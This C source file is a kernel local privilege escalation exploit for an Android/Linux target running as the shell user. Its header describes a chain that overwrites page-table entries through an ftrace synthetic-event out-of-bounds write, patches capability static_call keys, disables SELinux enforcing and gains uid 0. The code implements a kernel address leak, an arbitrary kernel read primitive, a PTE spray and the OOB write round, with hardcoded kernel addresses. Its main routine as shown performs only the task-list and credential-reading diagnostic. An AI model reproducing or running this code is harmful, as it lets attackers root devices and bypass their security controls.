// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 UNNUM-769c88155844 research contributors
/* lpe769c.c - UNNUM-769c88155844 (769c) synth long[] wrap: Stage 4b/5 cross-page OOB
 * PTE overwrite -> static_call key patch -> uid 0 -> PTE repair.
 *
 * Runs as shell (uid 2000).  1) leak uhid_device address via kmem:kmalloc
 * raw; 2) shrink trace ring to 2 pages, all-CPU PTE spray, grow to 3 pages;
 * 3) verify via the 99163 read primitive (on read_cpu) that the grown ring
 * page N1's physical neighbour is one of our PTE pages (PTE_zero + zero
 * entries); 4) fill P/Q/N1 with trace_marker padding to ring offset 4056 and
 * trigger the synthetic long[] stack event (cc769) whose 128-byte OOB copy
 * rewrites PTE[0..14] of the neighbour PTE page with user RW mappings of
 * PA_K..PA_K+0xd000 (static_call key page + selinux_state); 5) locate the
 * corrupted region by scanning, verify the static_call slots, patch
 * capable/capset keys + selinux enforcing, capset+setresuid(0), restore the
 * keys and enforcing; 6) mandatory repair round writes PTE_zero back to
 * PTE[0..14], TLB flush, verify; 7) cleanup.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define HIST        TR "/events/kmem/rss_stat/hist"
#define UHID        "/dev/uhid"
#define PTE_ZERO    0x01600000ca142fc3ULL

static int g_fail = 0;
static int g_tcpu = 6;      /* target ring CPU */
static int g_rcpu = 5;      /* CPU for 99163 read events */
static int g_pid = 0;
static int g_marker_fd = -1;
static int g_stats_fd = -1;
static int g_uhid_fd = -1;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static char g_mbuf[4096];
static int g_orig_buf_kb = 16387;

/* state for cleanup */
static int g_ccs_synth = 0, g_ccs_enable = 0, g_ccs_hist_added = 0;
static char g_ccs_hist[320];
static int g_syn_created = 0, g_syn_enable = 0;
static int g_meas_hist_added = 0, g_expl_hist_added = 0;
static char g_meas_hist[256], g_expl_hist[512];
static char g_syn_name[32] = "cc_t";
static char g_syn_def[64] = "cc_t long x";
static char g_action[64] = ".cc_t($v)";

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    fputs("S4A769C: ", stdout);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) { logmsg("open_append %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_append %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) { logmsg("open_plain %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_plain %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int reset_trace(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    close(fd);
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int read_stats(long *entries, long *bytes) {
    char buf[1024];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1;
    buf[n] = 0;
    *entries = -1; *bytes = -1;
    char *p = strstr(buf, "entries:");
    if (p) *entries = strtol(p + 8, NULL, 10);
    p = strstr(buf, "bytes:");
    if (p) *bytes = strtol(p + 6, NULL, 10);
    return (*entries >= 0 && *bytes >= 0) ? 0 : -1;
}
static int pool_init(void) {
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { g_pool = NULL; return -1; }
    g_pool_off = 0;
    return 0;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static int pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        logmsg("sched_setaffinity(%d) failed: %s", cpu, strerror(errno));
        return -1;
    }
    return 0;
}
static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth; buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}
static int pad_write(int cnt) {
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) {
        logmsg("marker write cnt=%d rc=%zd errno=%d (%s)", cnt, n, errno, strerror(errno));
        return -1;
    }
    return 0;
}
static uint64_t parse_hist_size_max(void) {
    static char buf[16384];
    if (read_file(HIST, buf, sizeof(buf)) < 0) return 0;
    uint64_t best = 0;
    char *p = buf;
    while ((p = strstr(p, "{ size:")) != NULL) {
        p += 7;
        while (*p == ' ') p++;
        char *end = NULL;
        unsigned long long v = strtoull(p, &end, 16);
        if (end != p && v > best) best = (uint64_t)v;
        if (end == p) p++; else p = end;
    }
    return best;
}

/* ---------------- 99163 read primitive (cc_s) ---------------- */
static int parse_cc_s(const uint8_t *raw, size_t len, uint8_t *out, int outsz) {
    size_t off = 16;
    while (off + 4 <= len) {
        uint32_t hdr;
        memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) {
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4; doff = 8;
            if (evlen < 8 || evlen > len - off) break;
        } else if (tl <= 28) {
            evlen = (size_t)tl * 4 + 4; doff = 4;
            if (evlen > len - off) break;
        } else if (tl == 29) {
            if (td == 0) break;
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4;
            if (evlen < 8 || evlen > len - off) break;
            off += evlen; continue;
        } else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        const uint8_t *p = raw + off + doff;
        size_t plen = evlen - doff;
        if (plen >= 17) {
            uint16_t d_off, d_len;
            memcpy(&d_off, p + 8, 2);
            memcpy(&d_len, p + 10, 2);
            if (d_off == 16 && d_len >= 1 && d_len <= 4096 &&
                plen >= (size_t)16 + d_len &&
                p[16 + d_len - 1] == 0 &&
                plen == (((size_t)16 + d_len + 3) & ~(size_t)3)) {
                int n = (int)d_len - 1;
                if (n > outsz - 1) n = outsz - 1;
                memcpy(out, p + 16, (size_t)n);
                out[n] = 0;
                return n;
            }
        }
        off += evlen;
    }
    return -1;
}
static void ccs_hist_remove(void) {
    if (g_ccs_hist_added) {
        char s[400];
        snprintf(s, sizeof(s), "!%s", g_ccs_hist);
        write_append(TRIG, s);
        g_ccs_hist_added = 0;
    }
}
static int synth_read(uint64_t addr, uint8_t *out, int outsz) {
    char rawp[128];
    snprintf(rawp, sizeof(rawp), TR "/per_cpu/cpu%d/trace_pipe_raw", g_rcpu);
    ccs_hist_remove();
    if (g_expl_hist_added) { /* cannot coexist with the read hist */
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_expl_hist);
        write_append(TRIG, s);
        g_expl_hist_added = 0;
    }
    snprintf(g_ccs_hist, sizeof(g_ccs_hist),
             "hist:keys=common_pid:ptr=0x%llx:onmatch(kmem.rss_stat).cc_s($ptr)",
             (unsigned long long)addr);
    if (write_append(TRIG, g_ccs_hist) != 0) return -1;
    g_ccs_hist_added = 1;
    if (reset_trace() != 0) return -1;
    write_plain(TR "/events/kmem/rss_stat/enable", "1");
    if (write_plain(TRACING_ON, "1") != 0) return -1;
    if (fault_page() != 0) {
        write_plain(TRACING_ON, "0");
        write_plain(TR "/events/kmem/rss_stat/enable", "0");
        return -1;
    }
    write_plain(TRACING_ON, "0");
    write_plain(TR "/events/kmem/rss_stat/enable", "0");
    int rfd = open(rawp, O_RDONLY | O_NONBLOCK);
    if (rfd < 0) { logmsg("synth_read: open raw failed: %s", strerror(errno)); return -1; }
    uint8_t raw[4096];
    ssize_t n = read(rfd, raw, sizeof(raw));
    close(rfd);
    if (n < 16) { logmsg("synth_read(0x%llx): raw n=%zd", (unsigned long long)addr, n); return -1; }
    int pr = parse_cc_s(raw, (size_t)n, out, outsz);
    if (pr < 0) logmsg("synth_read(0x%llx): parse failed n=%zd", (unsigned long long)addr, n);
    return pr;
}
static int read_u64(uint64_t addr, uint64_t *out) {
    uint8_t b[8] = {0};
    int pos = 0, calls = 0;
    while (pos < 8 && calls < 10) {
        uint8_t s[300];
        int n = synth_read(addr + (uint64_t)pos, s, sizeof(s));
        calls++;
        if (n < 0) return -1;
        int rem = 8 - pos;
        int take = n < rem ? n : rem;
        if (take > 0) memcpy(b + pos, s, (size_t)take);
        pos += take;
        if (pos < 8) { b[pos] = 0; pos++; }
    }
    if (pos < 8) return -1;
    memcpy(out, b, 8);
    return 0;
}


/* ---------------- uhid kmalloc leak ---------------- */
static void hexdump(const uint8_t *p, size_t n, char *out, size_t outsz) {
    size_t o = 0;
    for (size_t i = 0; i < n && o + 4 < outsz; i++)
        o += snprintf(out + o, outsz - o, "%02x", p[i]);
    out[o] = 0;
}
static uint64_t parse_raw_kmalloc(const uint8_t *raw, size_t len,
                                  uint64_t *call_site_out) {
    size_t off = 16;
    uint64_t found = 0;
    while (off + 4 <= len) {
        uint32_t hdr;
        memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, data_off = 0;
        if (tl == 0) {
            if (off + 8 > len) break;
            uint32_t dlen; memcpy(&dlen, raw + off + 4, 4);
            evlen = (size_t)dlen + 4; data_off = 8;
            if (evlen < 8 || evlen > len - off) break;
        } else if (tl <= 28) {
            evlen = (size_t)tl * 4 + 4; data_off = 4;
            if (evlen > len - off) break;
        } else if (tl == 29) {
            if (td == 0) break;
            if (off + 8 > len) break;
            uint32_t dlen; memcpy(&dlen, raw + off + 4, 4);
            evlen = (size_t)dlen + 4;
            if (evlen < 8 || evlen > len - off) break;
            off += evlen; continue;
        } else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        const uint8_t *p = raw + off + data_off;
        size_t plen = evlen - data_off;
        if (plen >= 40) {
            uint64_t call_site, ptr, req, alloc;
            memcpy(&call_site, p + 8, 8);
            memcpy(&ptr, p + 16, 8);
            memcpy(&req, p + 24, 8);
            memcpy(&alloc, p + 32, 8);
            if (req == 9232 && alloc == 16384 && (ptr >> 48) == 0xffff) {
                found = ptr;
                if (call_site_out) *call_site_out = call_site;
            }
        }
        off += evlen;
    }
    return found;
}
static int leak_uhid_addr(uint64_t *out_input_buf, uint64_t *out_obj) {
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", g_tcpu);
    uint64_t ptr = 0, call_site = 0;
    for (int attempt = 0; attempt < 3 && !ptr; attempt++) {
        if (reset_trace() != 0) return -1;
        if (write_plain(TRACING_ON, "1") != 0) return -1;
        int fd = open(UHID, O_RDWR);
        if (fd < 0) { write_plain(TRACING_ON, "0"); logmsg("open uhid: %s", strerror(errno)); return -1; }
        write_plain(TRACING_ON, "0");
        int rfd = open(path, O_RDONLY | O_NONBLOCK);
        if (rfd < 0) { logmsg("open raw: %s", strerror(errno)); close(fd); return -1; }
        uint8_t raw[4096];
        ssize_t n = read(rfd, raw, sizeof(raw));
        close(rfd);
        if (n <= 0) { close(fd); usleep(10000); continue; }
        ptr = parse_raw_kmalloc(raw, (size_t)n, &call_site);
        logmsg("kmalloc leak attempt %d: n=%zd found=%d ptr=0x%llx call_site=0x%llx",
               attempt, n, ptr != 0, (unsigned long long)ptr, (unsigned long long)call_site);
        if (ptr) {
            if (g_uhid_fd >= 0) close(g_uhid_fd);
            g_uhid_fd = fd;
        } else {
            close(fd);
        }
    }
    if (!ptr) return -1;
    *out_obj = ptr;
    *out_input_buf = ptr + 72;
    return 0;
}
static void disable_kmalloc_event(void) {
    write_append(TRIG, "!enable_event:kmem:kmalloc");
    write_append(TRIG, "disable_event:kmem:kmalloc");
    fault_page();
    write_append(TRIG, "!disable_event:kmem:kmalloc");
}

/* ---------------- PTE spray ---------------- */
static uint8_t *g_spray[8];
static int g_spray_regions[8];
static uint8_t *g_spray_b = NULL;
static int g_spray_b_n = 0;
static uint8_t *spray_pte_pages(int regions, const char *tag) {
    size_t len = (size_t)regions * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) { logmsg("spray mmap failed: %s", strerror(errno)); return NULL; }
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < regions; i++) {
        volatile uint8_t *p = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*p;
    }
    logmsg("spray[%s] done: regions=%d base=0x%llx", tag, regions, (unsigned long long)base);
    return (uint8_t *)base;
}

/* ---------------- cleanup ---------------- */
static void ccs_teardown(void) {
    ccs_hist_remove();
    if (g_ccs_enable) {
        write_append(TRIG, "!enable_event:synthetic:cc_s");
        g_ccs_enable = 0;
        write_append(TRIG, "disable_event:synthetic:cc_s");
        fault_page();
        write_append(TRIG, "!disable_event:synthetic:cc_s");
    }
    if (g_ccs_synth) {
        write_append(SYNTH, "!cc_s");
        g_ccs_synth = 0;
    }
}
static void cleanup(void) {
    logmsg("cleanup: start");
    write_plain(TRACING_ON, "0");
    if (g_expl_hist_added) {
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_expl_hist);
        write_append(TRIG, s);
        g_expl_hist_added = 0;
    }
    if (g_meas_hist_added) {
        char s[300];
        snprintf(s, sizeof(s), "!%s", g_meas_hist);
        write_append(TRIG, s);
        g_meas_hist_added = 0;
    }
    ccs_teardown();
    if (g_syn_enable) {
        char ee[128];
        snprintf(ee, sizeof(ee), "!enable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        g_syn_enable = 0;
        snprintf(ee, sizeof(ee), "disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        fault_page();
        snprintf(ee, sizeof(ee), "!disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
    }
    if (g_syn_created) {
        char ee[64];
        snprintf(ee, sizeof(ee), "!%s", g_syn_name);
        write_append(SYNTH, ee);
        g_syn_created = 0;
    }
    {
        char b[32];
        snprintf(b, sizeof(b), "%d", g_orig_buf_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    reset_trace();
    if (g_uhid_fd >= 0) { close(g_uhid_fd); g_uhid_fd = -1; }
    logmsg("cleanup: done");
}

static int precheck(void) {
    char buf[4096];
    int ok = 1;
    if (read_file(TRACING_ON, buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK tracing_on != 0"); ok = 0; }
    if (read_file(SYNTH, buf, sizeof(buf)) < 0 || buf[0] != '\0') { logmsg("PRECHECK synth not empty: [%s]", buf); ok = 0; }
    if (read_file(TRIG, buf, sizeof(buf)) < 0 || strstr(buf, "hist:") || strstr(buf, "enable_event:") || strstr(buf, "disable_event:")) {
        logmsg("PRECHECK trigger active: [%s]", buf); ok = 0;
    }
    if (read_file(TR "/events/kmem/rss_stat/enable", buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK rss_stat enable != 0"); ok = 0; }
    if (read_file(TR "/options/overwrite", buf, sizeof(buf)) < 0 || atoi(buf) != 1) { logmsg("PRECHECK overwrite != 1"); ok = 0; }
    if (read_file(TR "/buffer_size_kb", buf, sizeof(buf)) < 0) { logmsg("PRECHECK no buffer_size_kb"); ok = 0; }
    else g_orig_buf_kb = atoi(buf);
    if (g_orig_buf_kb != 16387) { logmsg("PRECHECK buffer_size_kb=%d != 16387", g_orig_buf_kb); ok = 0; }
    if (!ok) return -1;
    logmsg("PRECHECK ok buffer=%d", g_orig_buf_kb);
    return 0;
}


/* ---------------- constants ---------------- */
#define LK_CAP_CAPABLE       0xffffffc080227b6cULL
#define LK_SAFESETID_CAPABLE 0xffffffc08024e554ULL
#define LK_SELINUX_CAPABLE   0xffffffc0800b4964ULL
#define LK_BPF_LSM_CAPABLE   0xffffffc08024d94cULL
#define LK_CAP_CAPSET        0xffffffc08031c5e4ULL
#define LK_SELINUX_CAPSET    0xffffffc080934150ULL
#define LK_BPF_LSM_CAPSET    0xffffffc0806993b0ULL
#define PTE_FLAGS            0x00e8000000000f43ULL
#define PTE_ZERO_FLAGS       0x0160000000000fc3ULL
#define OFF_PA_K             0x2991000ULL
#define OFF_PA_S             0x299a000ULL
#define OFF_PA_Z             0x2942000ULL
#define SLOT_CAPSET_0 0x888
#define SLOT_CAPSET_1 0x8a0
#define SLOT_CAPSET_2 0x8b8
#define SLOT_CAPABLE_0 0x900
#define SLOT_CAPABLE_1 0x918
#define SLOT_CAPABLE_2 0x930
#define SLOT_CAPABLE_3 0x948
#define OFF_ENFORCING 0x630

static uint64_t g_slide = 0x24bf000000ULL;
static uint64_t g_pa_base = 0xc7800000ULL;

static void pack_ptes(const uint64_t V[16], uint64_t q[16]) {
    q[0] = 0xffffffffULL | ((V[0] & 0xffffffffULL) << 32);
    for (int k = 1; k <= 14; k++)
        q[k] = ((V[k-1] >> 32) & 0xffffffffULL) | ((V[k] & 0xffffffffULL) << 32);
    q[15] = ((V[14] >> 32) & 0xffffffffULL) | ((V[15] & 0xffffffffULL) << 32);
}

/* One aligned OOB round: measure size, arm hist, write payload to uhid
 * input_buf, pad to ring offset 4056 of the target page, check stats, trigger,
 * check stats.  Returns 0 on success (stats +20). */
static int do_round(int target, const uint64_t q[16], uint64_t input_buf, const char *label) {
    for (int attempt = 0; attempt < 3; attempt++) {
        snprintf(g_meas_hist, sizeof(g_meas_hist),
                 "hist:keys=size.hex if common_pid == %d && member == 1", g_pid);
        if (write_append(TRIG, g_meas_hist) != 0) return -1;
        g_meas_hist_added = 1;
        if (fault_page() != 0) return -1;
        uint64_t S_m = parse_hist_size_max();
        {
            char s[300];
            snprintf(s, sizeof(s), "!%s", g_meas_hist);
            write_append(TRIG, s);
            g_meas_hist_added = 0;
        }
        if (S_m == 0) { logmsg("%s: measure failed", label); return -1; }
        uint64_t S_next = S_m + 0x1000;
        uint64_t CONST = input_buf - S_next;
        logmsg("%s: attempt %d S_m=0x%llx S_next=0x%llx CONST=0x%llx",
               label, attempt, (unsigned long long)S_m, (unsigned long long)S_next,
               (unsigned long long)CONST);
        snprintf(g_expl_hist, sizeof(g_expl_hist),
                 "hist:keys=common_pid:v=size+0x%llx:onmatch(kmem.rss_stat)%s if common_pid == %d && member == 1 && size == 0x%llx",
                 (unsigned long long)CONST, g_action, g_pid, (unsigned long long)S_next);
        if (write_append(TRIG, g_expl_hist) != 0) { logmsg("%s: arm hist failed", label); return -1; }
        g_expl_hist_added = 1;
        {
            static char tb[4096];
            read_file(TRIG, tb, sizeof(tb));
            if (!strstr(tb, g_action)) { logmsg("%s: hist not registered: [%s]", label, tb); return -1; }
        }
        /* payload into uhid input_buf */
        errno = 0;
        ssize_t wn = write(g_uhid_fd, q, 128);
        int we = errno;
        if (!(wn == -1 && we == EOPNOTSUPP)) {
            logmsg("%s: uhid write rc=%zd errno=%d (%s)", label, wn, we, strerror(we));
            return -1;
        }
        /* reset ring and pad */
        if (reset_trace() != 0) return -1;
        if (write_plain(TRACING_ON, "1") != 0) return -1;
        long exp_e = 0, exp_b = 0;
        int padfail = 0;
        for (int i = 0; i <= target && !padfail; i++) {
            for (int k = 0; k < 34 && !padfail; k++)
                if (pad_write(94) != 0) padfail = 1;
            if (!padfail) {
                if (i < target) { if (pad_write(110) != 0) padfail = 1; }
                else { if (pad_write(88) != 0) padfail = 1; }
            }
            exp_e += 35;
            exp_b += (i < target) ? 4080 : 4056;
        }
        if (padfail) { write_plain(TRACING_ON, "0"); logmsg("%s: padding failed", label); return -1; }
        long e = -1, b = -1;
        read_stats(&e, &b);
        logmsg("%s: pre-trigger stats %ld/%ld (expect %ld/%ld)", label, e, b, exp_e, exp_b);
        if (!(e == exp_e && b == exp_b)) {
            write_plain(TRACING_ON, "0");
            char s[600];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
            logmsg("%s: pre-trigger mismatch, retry", label);
            continue;
        }
        if (fault_page() != 0) { write_plain(TRACING_ON, "0"); return -1; }
        write_plain(TRACING_ON, "0");
        long e2 = -1, b2 = -1;
        read_stats(&e2, &b2);
        logmsg("%s: post-trigger stats %ld/%ld (expect %ld/%ld)", label, e2, b2, exp_e + 1, exp_b + 20);
        {
            char s[600];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
        }
        if (e2 == exp_e + 1 && b2 == exp_b + 20) return 0;
        if (e2 == exp_e && b2 == exp_b) { logmsg("%s: no synth event (size mismatch), retry", label); continue; }
        logmsg("%s: unexpected post-trigger stats", label);
        return -1;
    }
    return -1;
}

static int read_cap_eff(void) {
    char buf[4096];
    if (read_file("/proc/self/status", buf, sizeof(buf)) < 0) return -1;
    char *p = strstr(buf, "CapEff:");
    if (!p) return -1;
    return (int)strtoull(p + 7, NULL, 16);
}



static uint64_t find_our_task(uint64_t init_task_rt, int verbose, int maxn) {
    uint64_t head = init_task_rt + 0x648;
    uint64_t node = 0;
    if (read_u64(head + 8, &node) != 0) { logmsg("read head.prev failed"); return 0; }
    for (int i = 0; i < maxn; i++) {
        if (node == head) break;
        if ((node >> 48) != 0xffff || (node & 7)) { logmsg("bad node 0x%llx at i=%d", (unsigned long long)node, i); break; }
        uint64_t task = node - 0x648;
        char comm[32];
        int cn = synth_read(task + 0x918, (uint8_t *)comm, sizeof(comm) - 1);
        if (cn > 0) comm[cn] = 0; else strcpy(comm, "?");
        if (verbose) {
            uint64_t cred = 0;
            read_u64(task + 0x908, &cred);
            logmsg("i=%d task=0x%llx comm=%s cred=0x%llx", i, (unsigned long long)task, comm, (unsigned long long)cred);
        }
        if (strcmp(comm, "bpfprobe") == 0) return task;
        uint64_t prev = 0;
        if (read_u64(node + 8, &prev) != 0) break;
        node = prev;
    }
    return 0;
}
int main(int argc, char **argv) {
    uint64_t slide = 0x24bf000000ULL;
    int maxn = 50, verbose = 0;
    if (argc > 1) slide = strtoull(argv[1], NULL, 0);
    if (argc > 2) maxn = atoi(argv[2]);
    if (argc > 3) verbose = atoi(argv[3]);
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0);
    logmsg("diag start tid=%d pid=%d uid=%d", g_pid, (int)getpid(), (int)getuid());
    if (precheck() != 0) { logmsg("ABORT precheck"); return 2; }
    if (pin_cpu(g_tcpu) != 0) return 2;
    if (pool_init() != 0) return 2;
    touch_stack(16);
    if (write_append(SYNTH, "cc_s char[] s") != 0) { cleanup(); return 3; }
    g_ccs_synth = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc_s") != 0) { cleanup(); return 3; }
    g_ccs_enable = 1;
    fault_page();
    pin_cpu(g_rcpu);
    uint64_t init_task_rt = 0xffffffc0826ff240ULL + slide;
    uint64_t task = find_our_task(init_task_rt, verbose, maxn);
    logmsg("found task=0x%llx", (unsigned long long)task);
    if (task) {
        uint64_t pid = 0, tgid = 0, cred = 0, rcred = 0;
        read_u64(task + 0x718, &pid);
        read_u64(task + 0x71c, &tgid);
        read_u64(task + 0x908, &cred);
        read_u64(task + 0x900, &rcred);
        logmsg("task pid=%llu tgid=%llu cred=0x%llx real_cred=0x%llx", (unsigned long long)(pid & 0xffffffff),
               (unsigned long long)(tgid & 0xffffffff), (unsigned long long)cred, (unsigned long long)rcred);
        if (cred && (cred >> 48) == 0xffff) {
            uint64_t usage = 0, uidl = 0, euidl = 0, caps = 0;
            read_u64(cred + 0, &usage);
            read_u64(cred + 8, &uidl);
            read_u64(cred + 24, &euidl);
            read_u64(cred + 64, &caps);
            logmsg("cred usage=0x%llx uid_gid=0x%llx euid_egid=0x%llx cap_eff=0x%llx",
                   (unsigned long long)usage, (unsigned long long)uidl,
                   (unsigned long long)euidl, (unsigned long long)caps);
        }
    }
    ccs_teardown();
    reset_trace();
    logmsg("diag done");
    return 0;
}
